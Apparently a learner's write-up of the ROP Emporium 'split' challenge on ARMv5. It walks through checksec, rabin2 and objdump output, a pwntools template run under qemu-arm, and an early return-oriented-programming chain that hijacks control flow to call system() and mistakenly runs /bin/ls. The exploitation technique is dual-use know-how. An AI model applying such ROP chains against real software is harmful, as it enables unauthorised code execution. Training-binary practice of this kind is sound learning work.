# split

Based on the [challenge description](https://ropemporium.com/challenge/split.html),
we need to call `system("/bin/cat flag.txt")`. Reviewing my
[notes](../../docs/PracticalROP.md), the address to the string will need to go
into register `r0`, a.k.a. `a1`. On ARM, I don't yet know what to expect for the
`usefulFunction` (if such a thing exists) that gives us a means of calling
`system()`. We shall see.

## Basic Survey

The `split_armv5` binary has the expected NX protections enabled, but not the
additional hurdles of stack canaries or PIE.

```sh
$ checksec split_armv5
[*] '/home/------/rop_emporium_all_challenges/armv5/2_split/split_armv5'
    Arch:       arm-32-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x10000)
    Stripped:   No
```

Our friend `rabin2` easily found the location of "/bin/cat flag.txt" at 0x2103c.

```sh
$ rabin2 -z split_armv5
nth paddr      vaddr      len size section type  string
―――――――――――――――――――――――――――――――――――――――――――――――――――――――
0   0x00000660 0x00010660 21  22   .rodata ascii split by ROP Emporium
1   0x00000678 0x00010678 6   7    .rodata ascii ARMv5\n
2   0x00000680 0x00010680 8   9    .rodata ascii \nExiting
3   0x0000068c 0x0001068c 43  44   .rodata ascii Contriving a reason to ask user for data...
4   0x000006bc 0x000106bc 10  11   .rodata ascii Thank you!
5   0x000006c8 0x000106c8 7   8    .rodata ascii /bin/ls
6   0x0000103c 0x0002103c 17  18   .data   ascii /bin/cat flag.txt
```

Running `armv5tel-unknown-linux-gnueabi-objdump -d split_armv5` uncovered
`usefulFunction`, but there is no `usefulGadgets` function.

```sh
000105d4 <usefulFunction>:
   105d4:       e92d4800        push    {fp, lr}
   105d8:       e28db004        add     fp, sp, #4
   105dc:       e59f0008        ldr     r0, [pc, #8]    @ 105ec <usefulFunction+0x18>
   105e0:       ebffff81        bl      103ec <system@plt>
   105e4:       e1a00000        nop                     @ (mov r0, r0)
   105e8:       e8bd8800        pop     {fp, pc}
   105ec:       000106c8        .word   0x000106c8
```

A quick glance at `objdump` output did not reveal a gadget to `pop` a value into
`r0`; however, the `ldr r0, [pc, #8]` looks intriguing. Before consulting
`ropper` on other gadget possibilities, I'd like to see if the usual `<PADDING>
+ <gadget address> + <MORE PADDING>` will place an arbitrary value under our
control into `r0`.

## A First Pass

Reading blogs on PwnTools recently reminded me that `pwn` will gladly generate
an exploit template, so let's try that.

```sh
$ pwn template split_armv5 > exploit.py
[*] Automatically detecting challenge binaries...
```

I like some things it did:

1. GDB integration is built-in, so I won't need to add an `argparse` flag or
comment out code to toggle running the exploit directly vs. in GDB.

2. I didn't know what `tbreak main` (as opposed to just `break main`) meant in
the `gdbscript`, but Google says it's a temporary (i.e., one time only)
breakpoint.

3. The `checksec` output is pasted directly into code comments. Much nicer than
seeing it in your terminal with every run.

4. There is also a shellcode template using `shellcraft`. I don't know how that
works, but good to know it's available when I grow into it.

Next I'll paste in some of the recurringly useful stuff I used in the x86_64
challenges.

I wrote a starter ROP chain, but quickly ran into the issue that I don't know
how to make the pwntools script run the binary through `qemu-arm`. Google helped
me add this:

```python
    elif args.QEMU:
        return process(['qemu-arm', '-g', '1234', exe.path] + argv, *a, **kw)
```

Here is an early version of the ROP Chain that I tried:

```sh
def rop_chain():
    '''Build the ROP Chain.'''
    payload = b"AAAAAAAAAABBBBBBBBBBCCCCCCCCCCEEEEEE"   # The customary 36 bytes
    gadget1 = p32(0x000105dc)                           # objdump -d
    gadget2 = p32(0x000105e0)
    string1 = p32(0x0002103c)                           # rabin2 -z

    payload += (gadget1 + string1)

    return payload
```

It was wrong, but it an interesting way. Instead of
`system("/bin/cat flag.txt")`, it called `system("/bin/ls")`.